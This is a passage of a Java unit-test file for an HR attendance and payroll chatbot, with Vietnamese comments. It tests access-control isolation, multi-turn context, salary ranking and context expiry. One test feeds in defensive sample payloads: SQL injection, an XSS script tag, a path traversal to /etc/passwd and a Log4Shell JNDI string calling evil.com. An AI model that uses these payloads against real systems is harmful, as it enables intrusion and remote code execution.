    void adv06_shouldStrictlyEnforceRule9NoUserCodeOrRawEnumAcrossAllOperations() {
        when(dataScopeService.canAccessUser(eq(20L), anyString())).thenReturn(true);
        when(dataScopeService.canAccessUser(eq(30L), anyString())).thenReturn(false);

        Attendance attA = Attendance.builder()
                .user(userNguyenVanA)
                .status(AttendanceStatus.LATE_AND_EARLY_LEAVE)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 45))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(20L), any())).thenReturn(List.of(attA));

        List<StructuredQueryPlan> plansToTest = List.of(
                // 1. LIST với cả authorized (20L) và unauthorized (30L)
                new StructuredQueryPlan(
                        "Liệt kê trạng thái chấm công phòng Kỹ thuật",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "Phòng Kỹ thuật"), List.of(RelationOp.MEMBERS)),
                        ConditionNode.AtomicPredicateNode.eq(AttributeKey.TODAY_CHECKIN_STATUS, "LATE_AND_EARLY_LEAVE"),
                        List.of(ProjectionClause.list(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 2. COUNT
                new StructuredQueryPlan(
                        "Đếm số người",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "Phòng Kỹ thuật"), List.of(RelationOp.MEMBERS)),
                        ConditionNode.AtomicPredicateNode.eq(AttributeKey.TODAY_CHECKIN_STATUS, "LATE_AND_EARLY_LEAVE"),
                        List.of(ProjectionClause.count(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 3. ASK trên người không có quyền (30L)
                new StructuredQueryPlan(
                        "Chấm công của Trần Thị B",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Trần Thị B"), List.of()),
                        null,
                        List.of(ProjectionClause.ask(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 4. ASK trên người có quyền (20L) với enum LATE_AND_EARLY_LEAVE
                new StructuredQueryPlan(
                        "Chấm công của Nguyễn Văn A",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Nguyễn Văn A"), List.of()),
                        null,
                        List.of(ProjectionClause.ask(AttributeKey.TODAY_CHECKIN_STATUS))
                ),
                // 5. VERIFY
                new StructuredQueryPlan(
                        "Xác minh lương Nguyễn Văn A",
                        new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Nguyễn Văn A"), List.of()),
                        null,
                        List.of(ProjectionClause.verify(AttributeKey.BASE_SALARY, 25_000_000.0))
                )
        );

        Pattern forbiddenCodePattern = Pattern.compile("(?i)(?:Mã\\s*NV|ID\\s*:|NV\\d+|\\(\\d+\\)|ROLE_|SCOPE_|ON_TIME|LATE_AND_EARLY_LEAVE|FORGOT_CHECKOUT)");

        for (StructuredQueryPlan p : plansToTest) {
            var res = executor.execute(p, directorUser);
            String output = res.renderedAnswer();
            assertNotNull(output);
            assertFalse(forbiddenCodePattern.matcher(output).find(),
                    "Vi phạm Rule 9 trong câu trả lời: " + output);
        }
    }

    @Test
    @DisplayName("ADV-07 (Empty / Null / Malicious SQLi-XSS Payload): Chống khớp toàn bộ DB khi Seed rỗng và xử lý an toàn payload độc hại")
    void adv07_shouldHandleNullBlankAndMaliciousPayloadsSafelyWithoutMatchingAllUsers() {
        List<String> maliciousInputs = Arrays.asList(
                null,
                "",
                "   \t\n  ",
                "' OR 1=1 --",
                "'; DROP TABLE users; --",
                "<script>alert('xss')</script>",
                "../../../etc/passwd",
                "${jndi:ldap://evil.com/a}"
        );

        for (String payload : maliciousInputs) {
            StructuredQueryPlan plan = assertDoesNotThrow(() -> compiler.compile(payload, userNguyenVanA));
            assertNotNull(plan);
            var execResult = assertDoesNotThrow(() -> executor.execute(plan, userNguyenVanA));
            assertNotNull(execResult);
            assertNotNull(execResult.renderedAnswer());
        }

        // Kiểm tra đặc biệt lỗ hổng Seed NAMED_USER / NAMED_DEPARTMENT với chuỗi rỗng hoặc ký tự đặc biệt:
        // Tuyệt đối KHÔNG ĐƯỢC khớp toàn bộ user trong DB (do "".contains("") == true)!
        SubjectPipeline emptyNamedUserPipeline = new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "   "), List.of());
        var emptyUserRes = resolver.resolve(emptyNamedUserPipeline, userNguyenVanA);
        assertTrue(emptyUserRes.resolvedUserIds().isEmpty(),
                "NAMED_USER với nameFilter rỗng tuyệt đối không được khớp toàn bộ User trong DB!");

        SubjectPipeline symbolNamedDeptPipeline = new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "   "), List.of());
        var emptyDeptRes = resolver.resolve(symbolNamedDeptPipeline, userNguyenVanA);
        assertTrue(emptyDeptRes.resolvedUserIds().isEmpty(),
                "NAMED_DEPARTMENT với nameFilter rỗng tuyệt đối không được khớp toàn bộ Department trong DB!");
    }

    @Test
    @DisplayName("ADV-08 (Multi-Thread Concurrent Execution): 16 luồng đồng thời với các User có quyền hạn khác nhau không bị rò rỉ dữ liệu chéo")
    void adv08_shouldMaintainThreadSafetyAndRbacIsolationUnder16ConcurrentThreads() throws Exception {
        // Cấu hình quyền hạn phân biệt rõ ràng theo từng targetUserId:
        // - userNguyenVanA (20L) chỉ xem được chính mình (20L)
        // - managerTech (10L) được phép xem 20L và 30L (cùng Phòng Kỹ thuật), nhưng KHÔNG được phép xem 40L (Phòng Nhân sự)
        // - directorUser (1L) chỉ xem được chính mình trong bài test cô lập hoặc theo mock cụ thể
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(false);

        int threadCount = 16;
        ExecutorService pool = Executors.newFixedThreadPool(threadCount);
        CountDownLatch startLatch = new CountDownLatch(1);
        List<Future<Boolean>> futures = new ArrayList<>();

        for (int i = 0; i < threadCount; i++) {
            final int taskIndex = i;
            futures.add(pool.submit(() -> {
                startLatch.await(5, TimeUnit.SECONDS);
                if (taskIndex % 2 == 0) {
                    // Luồng chẵn: userNguyenVanA (20L) hỏi lương của chính mình -> Phải được phép và thấy 20.000.000 VNĐ
                    var selfRes = executor.execute("Mức lương cơ bản của tôi là bao nhiêu?", userNguyenVanA);
                    return selfRes.renderedAnswer().contains("20.000.000 VNĐ")
                            && !selfRes.renderedAnswer().contains("35.000.000 VNĐ")
                            && selfRes.unauthorizedUserIds().isEmpty();
                } else {
                    // Luồng lẻ: userNguyenVanA (20L) cố hỏi lương của Lê Văn C (40L - 35 triệu) -> Phải bị chặn RBAC!
                    StructuredQueryPlan crossPlan = new StructuredQueryPlan(
                            "Lương cơ bản của Lê Văn C",
                            new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Lê Văn C"), List.of()),
                            ConditionNode.AtomicPredicateNode.gt(AttributeKey.BASE_SALARY, 10_000_000.0),
                            List.of(ProjectionClause.ask(AttributeKey.BASE_SALARY))
                    );
                    var crossRes = executor.execute(crossPlan, userNguyenVanA);
                    return crossRes.matchingUserIds().isEmpty()
                            && crossRes.unauthorizedUserIds().contains(40L)
                            && crossRes.renderedAnswer().contains("không có quyền truy cập dữ liệu riêng tư")
                            && !crossRes.renderedAnswer().contains("35.000.000 VNĐ");
                }
            }));
        }

        startLatch.countDown();
        pool.shutdown();
        assertTrue(pool.awaitTermination(15, TimeUnit.SECONDS));

        for (int i = 0; i < futures.size(); i++) {
            assertTrue(futures.get(i).get(), "Luồng thứ " + i + " bị sai lệch kết quả hoặc rò rỉ dữ liệu chéo!");
        }
    }

    // =========================================================================
    // GIAI ĐOẠN 2 (STAGE 5): MULTI-TURN ENTITY CONTEXT & EXTREMUM RANKING TESTS
    // - Nhóm Verification bổ sung: VC-09 .. VC-13 (5 test cases)
    // - Nhóm Adversarial bổ sung: ADV-09 .. ADV-13 (5 test cases)
    // =========================================================================

    @Test
    @DisplayName("VC-09: Hội thoại đa lượt 3 bước liên tiếp (Quản lý của Nguyễn Văn A -> người đó -> nhân viên của người đó có ai đi muộn)")
    void vc09_shouldExecuteThreeTurnConversationalChainWithContextPronouns() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        // Chấm công của Hoàng Trưởng Phòng (10L): ON_TIME lúc 07:50
        Attendance attMgr = Attendance.builder()
                .user(managerTech)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(7, 50))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(10L), any())).thenReturn(List.of(attMgr));

        // Nhân viên của Hoàng Trưởng Phòng: Nguyễn Văn A (20L) đi muộn (LATE), Trần Thị B (30L) đúng giờ (ON_TIME)
        Attendance attA = Attendance.builder()
                .user(userNguyenVanA)
                .status(AttendanceStatus.LATE)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 35))))
                .build();
        Attendance attB = Attendance.builder()
                .user(userTranThiB)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 0))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(20L), any())).thenReturn(List.of(attA));
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(30L), any())).thenReturn(List.of(attB));

        // Lượt 1: Hỏi quản lý của Nguyễn Văn A
        var turn1 = executor.execute("Quản lý của Nguyễn Văn A là ai?", directorUser);
        assertEquals(Set.of(10L), turn1.candidateUserIds(), "Lượt 1 phải giải ra Hoàng Trưởng Phòng (10L)");
        assertTrue(turn1.renderedAnswer().contains("Hoàng Trưởng Phòng"));

        // Lượt 2: Dùng đại từ ngữ cảnh "người đó" hỏi đồng thời 2 thuộc tính (chấm công + lương cơ bản)
        var turn2 = executor.execute("Hôm nay người đó đã chấm công chưa và lương cơ bản bao nhiêu?", directorUser);
        assertEquals(SeedType.CONTEXT_USER, turn2.plan().subjectPipeline().seed().type());
        assertEquals(Set.of(10L), turn2.candidateUserIds(), "Lượt 2 'người đó' phải trỏ đúng vào Hoàng Trưởng Phòng (10L)");
        assertTrue(turn2.renderedAnswer().contains("07:50"));
        assertTrue(turn2.renderedAnswer().contains("40.000.000 VNĐ"));

        // Lượt 3: Chuỗi quan hệ trên đại từ ngữ cảnh "Thế nhân viên của người đó có ai đi muộn không?"
        var turn3 = executor.execute("Thế nhân viên của người đó có ai đi muộn không?", directorUser);
        assertEquals(SeedType.CONTEXT_USER, turn3.plan().subjectPipeline().seed().type());
        assertTrue(turn3.plan().subjectPipeline().steps().contains(RelationOp.SUBORDINATES));
        assertEquals(Set.of(20L), turn3.matchingUserIds(), "Lượt 3 phải lọc đúng Nguyễn Văn A (20L) đi muộn trong các nhân viên của 10L");
        assertTrue(turn3.renderedAnswer().contains("Nguyễn Văn A"));
        assertFalse(turn3.renderedAnswer().contains("Trần Thị B"));
    }

    @Test
    @DisplayName("VC-10: Câu hỏi nối tiếp lược giản (Elliptical Follow-up): 'Thế còn Trần Thị B thì sao?' kế thừa đầy đủ cả 2 ProjectionClause")
    void vc10_shouldInheritMultipleProjectionsOnEllipticalFollowUpQuery() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        // Lượt 1: Hỏi lương cơ bản VÀ số ngày phép năm của Nguyễn Văn A
        var turn1 = executor.execute("Cho xem mức lương cơ bản và số ngày phép năm khả dụng của Nguyễn Văn A", directorUser);
        assertEquals(2, turn1.plan().projections().size());
        assertTrue(turn1.renderedAnswer().contains("20.000.000 VNĐ"));
        assertTrue(turn1.renderedAnswer().contains("10"));

        // Lượt 2: Hỏi lược giản "Thế còn Trần Thị B thì sao?"
        var turn2 = executor.execute("Thế còn Trần Thị B thì sao?", directorUser);
        assertEquals(SeedType.NAMED_USER, turn2.plan().subjectPipeline().seed().type());
        assertEquals("Trần Thị B", turn2.plan().subjectPipeline().seed().nameFilter());
        assertEquals(2, turn2.plan().projections().size(), "Lượt 2 phải kế thừa cả 2 ProjectionClause từ lượt 1");
        assertTrue(turn2.renderedAnswer().contains("25.000.000 VNĐ"), "Phải hiển thị lương cơ bản của Trần Thị B");
        assertTrue(turn2.renderedAnswer().contains("8"), "Phải hiển thị số ngày phép của Trần Thị B");
    }

    @Test
    @DisplayName("VC-11: Toán tử QueryOp.MAX & QueryOp.MIN có xử lý đồng hạng (Tie-handling) và Top N (topLimit = 2)")
    void vc11_shouldHandleTiesAndTopLimitInExtremumRanking() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        // Giả sử trong phòng Kỹ thuật có 2 người đồng hạng số lần đi muộn cao nhất = 4 lần (20L và 30L), và 10L = 1 lần, 1L = 0 lần
        Attendance lateRec = Attendance.builder().status(AttendanceStatus.LATE).build();
        when(attendanceRepository.findByDateBetweenAndUserIdIn(any(), any(), eq(List.of(20L))))
                .thenReturn(List.of(lateRec, lateRec, lateRec, lateRec));
        when(attendanceRepository.findByDateBetweenAndUserIdIn(any(), any(), eq(List.of(30L))))
                .thenReturn(List.of(lateRec, lateRec, lateRec, lateRec));
        when(attendanceRepository.findByDateBetweenAndUserIdIn(any(), any(), eq(List.of(10L))))
                .thenReturn(List.of(lateRec));
        when(attendanceRepository.findByDateBetweenAndUserIdIn(any(), any(), eq(List.of(1L))))
                .thenReturn(Collections.emptyList());

        // 1. Kiểm tra đồng hạng tại MAX (topLimit = 1 vẫn phải trả về cả 2 người đồng hạng 4 lần)
        var tieMaxResult = executor.execute("Trong phòng Kỹ thuật tháng này ai đi muộn nhiều nhất?", directorUser);
        assertEquals(Set.of(20L, 30L), tieMaxResult.matchingUserIds(), "Đồng hạng 4 lần phải trả về cả Nguyễn Văn A và Trần Thị B");
        assertTrue(tieMaxResult.renderedAnswer().contains("Nguyễn Văn A"));
        assertTrue(tieMaxResult.renderedAnswer().contains("Trần Thị B"));
        assertTrue(tieMaxResult.renderedAnswer().contains("4 lần"));

        // 2. Kiểm tra Top 2 mức lương thấp nhất trong phòng Kỹ thuật (20L = 20tr, 30L = 25tr, 10L = 40tr, 1L = 80tr)
        var top2MinSalary = executor.execute("Top 2 nhân viên có mức lương cơ bản thấp nhất trong phòng Kỹ thuật", directorUser);
        assertEquals(QueryOp.MIN, top2MinSalary.plan().projections().get(0).queryOp());
        assertEquals(2, top2MinSalary.plan().projections().get(0).topLimit());
        assertEquals(Set.of(20L, 30L), top2MinSalary.matchingUserIds());
        assertTrue(top2MinSalary.renderedAnswer().contains("20.000.000 VNĐ"));
        assertTrue(top2MinSalary.renderedAnswer().contains("25.000.000 VNĐ"));
        assertFalse(top2MinSalary.renderedAnswer().contains("80.000.000 VNĐ"));
    }

    @Test
    @DisplayName("VC-12: Kết hợp Xếp hạng cực trị + Hội thoại đa lượt: Lượt 1 hỏi ai lương cao nhất -> Lượt 2 hỏi 'Hôm nay người đó check-in lúc mấy giờ?'")
    void vc12_shouldChainExtremumWinnerIntoNextConversationalTurn() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        Attendance attDirector = Attendance.builder()
                .user(directorUser)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(7, 45))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(1L), any())).thenReturn(List.of(attDirector));

        // Lượt 1: Trong phòng Kỹ thuật ai có mức lương cơ bản cao nhất? -> Phạm Giám Đốc (1L - 80 triệu)
        var turn1 = executor.execute("Trong phòng Kỹ thuật ai có mức lương cơ bản cao nhất?", directorUser);
        assertEquals(Set.of(1L), turn1.matchingUserIds());
        assertTrue(turn1.renderedAnswer().contains("Phạm Giám Đốc"));
        assertTrue(turn1.renderedAnswer().contains("80.000.000 VNĐ"));

        // Lượt 2: Hỏi tiếp "Hôm nay người đó check-in lúc mấy giờ?" -> Tự động trỏ vào 1L
        var turn2 = executor.execute("Hôm nay người đó check-in lúc mấy giờ?", directorUser);
        assertEquals(SeedType.CONTEXT_USER, turn2.plan().subjectPipeline().seed().type());
        assertEquals(Set.of(1L), turn2.candidateUserIds());
        assertTrue(turn2.renderedAnswer().contains("07:45"));
    }

    @Test
    @DisplayName("VC-13: Tích hợp đầu-cuối qua PolicyChatService.chat(...) với hội thoại đa lượt và xếp hạng cực trị")
    void vc13_shouldExecuteMultiTurnAndExtremumThroughPolicyChatService() {
        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(directorUser);
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        PolicyEmbeddingService embeddingService = Mockito.mock(PolicyEmbeddingService.class);
        PolicyRepository policyRepository = Mockito.mock(PolicyRepository.class);
        UserPersonalContextService personalContextService = new UserPersonalContextService(attendanceRepository, annualLeaveService);
        InquiryContextFactory contextFactory = new InquiryContextFactory(
                dataScopeService,
                userShiftScheduleRepository,
                attendanceRepository,
                annualLeaveService,
                leaveRequestRepository,
                userRepository,
                null,
                new SecurityPrivacyInterceptor(),
                contractSalaryVersionRepository
        );

        PolicyChatService chatService = new PolicyChatService(
                embeddingService,
                null,
                policyRepository,
                authService,
                personalContextService,
                contextFactory,
                Collections.emptyList(),
                new SecurityPrivacyInterceptor(),
                executor
        );

        // Lượt 1 qua PolicyChatService: Xếp hạng cực trị
        ChatRequest req1 = new ChatRequest();
        req1.setMessage("Trong phòng Kỹ thuật ai có mức lương cơ bản thấp nhất?");
        ChatResponse res1 = chatService.chat(req1);
        assertFalse(res1.isFallback());
        assertTrue(res1.getReply().contains("Nguyễn Văn A"));
        assertTrue(res1.getReply().contains("20.000.000 VNĐ"));

        // Lượt 2 qua PolicyChatService: Hỏi tiếp bằng đại từ ngữ cảnh "người đó"
        ChatRequest req2 = new ChatRequest();
        req2.setMessage("Người đó còn bao nhiêu ngày phép năm?");
        ChatResponse res2 = chatService.chat(req2);
        assertFalse(res2.isFallback());
        assertTrue(res2.getReply().contains("Nguyễn Văn A"));
        assertTrue(res2.getReply().contains("10"));
    }

    @Test
    @DisplayName("ADV-09 (Cross-User Memory Isolation Attack): User B tuyệt đối không đọc được bộ nhớ ngữ cảnh đa lượt của User A")
    void adv09_shouldStrictlyIsolateConversationMemoryBetweenDifferentUsers() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);
        executor.getConversationEntityMemory().clearAll();

        // Giám đốc (1L) vừa tra cứu hồ sơ của Lê Văn C (40L)
        var directorTurn = executor.execute("Mức lương cơ bản của Lê Văn C là bao nhiêu?", directorUser);
        assertEquals(Set.of(40L), directorTurn.candidateUserIds());

        // Ngay lập tức Nguyễn Văn A (20L) gửi câu hỏi dùng đại từ "người đó" để cố đọc lén ngữ cảnh của Giám đốc
        var attackerTurn = executor.execute("Mức lương cơ bản của người đó là bao nhiêu?", userNguyenVanA);

        assertTrue(attackerTurn.candidateUserIds().isEmpty(),
                "Bộ nhớ phiên của userNguyenVanA (20L) phải hoàn toàn rỗng, không được lẫn với directorUser (1L)!");
        assertTrue(attackerTurn.renderedAnswer().contains("Hiện chưa có ngữ cảnh đối tượng"),
                "Phải trả về thông báo chưa có ngữ cảnh cho User B");
        assertFalse(attackerTurn.renderedAnswer().contains("Lê Văn C"));
        assertFalse(attackerTurn.renderedAnswer().contains("35.000.000 VNĐ"));
    }

    @Test
    @DisplayName("ADV-10 (TTL Expiration Boundary 15m01s): Ngữ cảnh tự động hết hạn và bị xóa sau đúng 15 phút 1 giây")
    void adv10_shouldExpireAndPurgeConversationContextAfter15Minutes1Second() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        java.time.Instant t0 = java.time.Instant.parse("2026-11-06T08:00:00Z");
        java.time.ZoneId zone = java.time.ZoneId.of("Asia/Ho_Chi_Minh");
        java.time.Clock baseClock = java.time.Clock.fixed(t0, zone);
        executor.getConversationEntityMemory().clearAll();
        executor.getConversationEntityMemory().setClock(baseClock);

        // Lượt 1 tại thời điểm t0: Tra cứu Trần Thị B (30L)
        var turn1 = executor.execute("Số ngày phép năm khả dụng của Trần Thị B là bao nhiêu?", directorUser);
        assertEquals(Set.of(30L), turn1.candidateUserIds());

        // Tại thời điểm t0 + 14 phút 59 giây (chưa quá 15 phút): Vẫn còn hiệu lực
        executor.getConversationEntityMemory().setClock(java.time.Clock.offset(baseClock, java.time.Duration.ofSeconds(14 * 60 + 59)));
        var validTurn = executor.execute("Người đó còn bao nhiêu ngày phép?", directorUser);
        assertEquals(Set.of(30L), validTurn.candidateUserIds());
        assertTrue(validTurn.renderedAnswer().contains("Trần Thị B"));

        // Dịch đồng hồ thêm 15 phút 1 giây kể từ lần tương tác gần nhất -> Quá hạn TTL 15 phút!
        java.time.Clock expiredClock = java.time.Clock.offset(
                java.time.Clock.offset(baseClock, java.time.Duration.ofSeconds(14 * 60 + 59)),
                java.time.Duration.ofSeconds(15 * 60 + 1)
        );
        executor.getConversationEntityMemory().setClock(expiredClock);

        var expiredTurn = executor.execute("Người đó còn bao nhiêu ngày phép?", directorUser);
        assertTrue(expiredTurn.candidateUserIds().isEmpty(), "Sau 15m01s không tương tác, snapshot phải bị xóa");
        assertTrue(expiredTurn.renderedAnswer().contains("Hiện chưa có ngữ cảnh đối tượng")
                || expiredTurn.renderedAnswer().contains("hết hạn"));
    }

    @Test
    @DisplayName("ADV-11 (RBAC Inference Attack via Ranking MAX/MIN): Kẻ tấn công dùng xếp hạng MAX/MIN để dò lương của đồng nghiệp/trưởng phòng")
    void adv11_shouldBlockUnauthorizedCandidatesBeforeExtremumRanking() {
        // userNguyenVanA (20L, lương 20tr) chỉ có quyền trên chính mình (20L), KHÔNG có quyền payroll:read trên 1L (80tr), 10L (40tr), 30L (25tr), 40L (35tr)
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(false);

        // Kịch bản 1: Hỏi ai lương cao nhất trong Phòng Kỹ thuật (gồm 1L, 10L, 20L, 30L)
        var resTech = executor.execute("Trong phòng Kỹ thuật ai có mức lương cơ bản cao nhất?", userNguyenVanA);

        // Chỉ duy nhất bản thân (20L) nằm trong authorizedPool; 1L, 10L, 30L bắt buộc bị chặn trước khi xếp hạng!
        assertEquals(Set.of(20L), resTech.matchingUserIds());
        assertEquals(Set.of(1L, 10L, 30L), resTech.unauthorizedUserIds());
        assertFalse(resTech.renderedAnswer().contains("80.000.000 VNĐ"), "Tuyệt đối không được lộ lương 80tr của Giám đốc");
        assertFalse(resTech.renderedAnswer().contains("40.000.000 VNĐ"), "Tuyệt đối không được lộ lương 40tr của Trưởng phòng");
        assertFalse(resTech.renderedAnswer().contains("25.000.000 VNĐ"), "Tuyệt đối không được lộ lương 25tr của Trần Thị B");

        // Kịch bản 2: Hỏi ai lương cao nhất trong Phòng Nhân sự (chỉ có 40L - Lê Văn C, người hỏi không có quyền trên bất kỳ ai)
        var resHr = executor.execute("Trong phòng Nhân sự ai có mức lương cơ bản cao nhất?", userNguyenVanA);
        assertTrue(resHr.matchingUserIds().isEmpty(), "Không có quyền trên toàn bộ ứng viên thì matchingUserIds phải rỗng");
        assertEquals(Set.of(40L), resHr.unauthorizedUserIds());
        assertTrue(resHr.renderedAnswer().contains("không có quyền truy cập dữ liệu riêng tư để xếp hạng"));
        assertTrue(resHr.renderedAnswer().contains("Lê Văn C"), "Vẫn hiển thị danh bạ công vụ PUBLIC");
        assertFalse(resHr.renderedAnswer().contains("35.000.000 VNĐ"), "Tuyệt đối không lộ mức lương 35tr của Lê Văn C");
    }

    @Test
    @DisplayName("ADV-12 (Zero-Violation Extremum Edge-Case): Hỏi 'ai đi muộn nhiều nhất' khi tất cả thành viên đều có 0 lần đi muộn")
    void adv12_shouldReportZeroLateViolationsInsteadOfFalseWinnersWhenAllAreZero() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);
        // Tất cả nhân sự trong phòng Kỹ thuật đều có 0 lần đi muộn trong tháng
        when(attendanceRepository.findByDateBetweenAndUserIdIn(any(), any(), anyList()))
                .thenReturn(Collections.emptyList());

        var result = executor.execute("Trong phòng Kỹ thuật tháng này ai đi muộn nhiều nhất?", directorUser);

        assertTrue(result.matchingUserIds().isEmpty(),
                "Khi tất cả đều 0 lần đi muộn, không được gán bất kỳ ai là người vi phạm đi muộn nhiều nhất!");
        assertTrue(result.renderedAnswer().contains("0 lần"),
                "Phải trả về thông báo rõ ràng tất cả đều có 0 lần đi muộn");
    }

    @Test
    @DisplayName("ADV-13 (Unaccented Slang Multi-Turn & Ranking + Rule 9 Strict Check): Hội thoại không dấu liên tiếp và kiểm tra Rule 9")
    void adv13_shouldSupportUnaccentedMultiTurnExtremumAndEnforceRule9() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);
        executor.getConversationEntityMemory().clearAll();

        Attendance attDirector = Attendance.builder()
                .user(directorUser)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 0))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(1L), any())).thenReturn(List.of(attDirector));

        Pattern forbiddenRule9Pattern = Pattern.compile("(?i)(?:Mã\\s*NV|ID\\s*:|NV\\d+|\\(\\d+\\)|ROLE_|SCOPE_|ON_TIME|LATE_AND_EARLY_LEAVE|FORGOT_CHECKOUT)");

        // Lượt 1 (Không dấu): "trong phong ky thuat ai luong cao nhat"
        var turn1 = executor.execute("trong phong ky thuat ai luong cao nhat", directorUser);
        assertEquals(QueryOp.MAX, turn1.plan().projections().get(0).queryOp());
        assertEquals(AttributeKey.BASE_SALARY, turn1.plan().projections().get(0).attribute());
        assertEquals(Set.of(1L), turn1.matchingUserIds());
        assertTrue(turn1.renderedAnswer().contains("Phạm Giám Đốc"));
        assertTrue(turn1.renderedAnswer().contains("80.000.000 VNĐ"));
        assertFalse(forbiddenRule9Pattern.matcher(turn1.renderedAnswer()).find(),
                "Vi phạm Rule 9 ở lượt 1: " + turn1.renderedAnswer());

        // Lượt 2 (Không dấu): "hom nay nguoi do da cham cong chua"
        var turn2 = executor.execute("hom nay nguoi do da cham cong chua", directorUser);
        assertEquals(SeedType.CONTEXT_USER, turn2.plan().subjectPipeline().seed().type());
        assertEquals(Set.of(1L), turn2.candidateUserIds());
        assertTrue(turn2.renderedAnswer().contains("08:00"));
        assertTrue(turn2.renderedAnswer().contains("Đúng giờ"));
        assertFalse(forbiddenRule9Pattern.matcher(turn2.renderedAnswer()).find(),
                "Vi phạm Rule 9 ở lượt 2: " + turn2.renderedAnswer());
    }

    @Test
    @DisplayName("VC-14: Tra cứu danh bạ Phòng ban theo tên ('Phòng Nhân sự') và theo chức năng ('bộ phận phụ trách về lương', 'bộ phần tính lương') qua PolicyChatService có PersonalManagerInfoHandler")
    void vc14_shouldResolveDepartmentByNameAndByFunctionalDomainWithoutBeingInterceptedByPersonalManagerHandler() {
        User chiefAccountant = User.builder()
                .id(11L)
                .fullName("Trần Thị Mai")
                .email("chief.accountant@demo.local")
                .branch(hqBranch)
                .build();

        Department accountingDept = Department.builder()
                .id(4000L)
                .departmentName("Phòng Kế toán - Tài chính")
                .domain("PAYROLL")
                .description("Quản trị dòng tiền, hạch toán và tính toán bảng lương")
                .manager(chiefAccountant)
                .branch(hqBranch)
                .build();
        chiefAccountant.setDepartmentEntity(accountingDept);

        when(userRepository.findAll()).thenReturn(List.of(directorUser, managerTech, userNguyenVanA, userTranThiB, userLeVanC, userOrphanDept, chiefAccountant));
        when(userRepository.findById(11L)).thenReturn(Optional.of(chiefAccountant));
        when(departmentRepository.findAll()).thenReturn(List.of(techDept, hrDept, unstaffedMgrDept, accountingDept));
        when(departmentRepository.findById(4000L)).thenReturn(Optional.of(accountingDept));

        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(userNguyenVanA); // Nhân viên thuộc Phòng Kỹ thuật (Trưởng phòng: Hoàng Trưởng Phòng)

        PolicyEmbeddingService embeddingService = Mockito.mock(PolicyEmbeddingService.class);
        PolicyRepository policyRepository = Mockito.mock(PolicyRepository.class);
        UserPersonalContextService personalContextService = new UserPersonalContextService(attendanceRepository, annualLeaveService);
        InquiryContextFactory contextFactory = new InquiryContextFactory(
                dataScopeService,
                userShiftScheduleRepository,
                attendanceRepository,
                annualLeaveService,
                leaveRequestRepository,
                userRepository,
                null,
                new SecurityPrivacyInterceptor(),
                contractSalaryVersionRepository
        );

        PolicyChatService chatService = new PolicyChatService(
                embeddingService,
                null,
                policyRepository,
                authService,
                personalContextService,
                contextFactory,
                List.of(new com.attendance.module.chatbot.service.handler.PersonalManagerInfoHandler()),
                new SecurityPrivacyInterceptor(),
                executor
        );

        // 1. Hỏi trưởng phòng của chính mình -> Trả về Hoàng Trưởng Phòng (Phòng Kỹ thuật)
        ChatResponse resMyMgr = chatService.chat(ChatRequest.builder().message("cho t xin thông tin của trưởng phòng của tôi").build());
        assertTrue(resMyMgr.getReply().contains("Hoàng Trưởng Phòng"));
        assertTrue(resMyMgr.getReply().contains("hoang.tp@congty.com"),
                resMyMgr.getReply() + "\nPLAN: " + executor.execute("cho t xin thông tin của trưởng phòng của tôi", userNguyenVanA).plan());

        // 2. Hỏi "tôi đang có 1 vài nội dung cần liên hệ đến bộ phần tính lương" -> Phải ra Phòng Kế toán - Tài chính (Trần Thị Mai)
        ChatResponse resPayroll1 = chatService.chat(ChatRequest.builder().message("tôi đang có 1 vài nội dung cần liên hệ đến bộ phần tính lương").build());
        assertTrue(resPayroll1.getReply().contains("Phòng Kế toán - Tài chính"), "Phải nhận diện đúng Phòng Kế toán - Tài chính: " + resPayroll1.getReply());
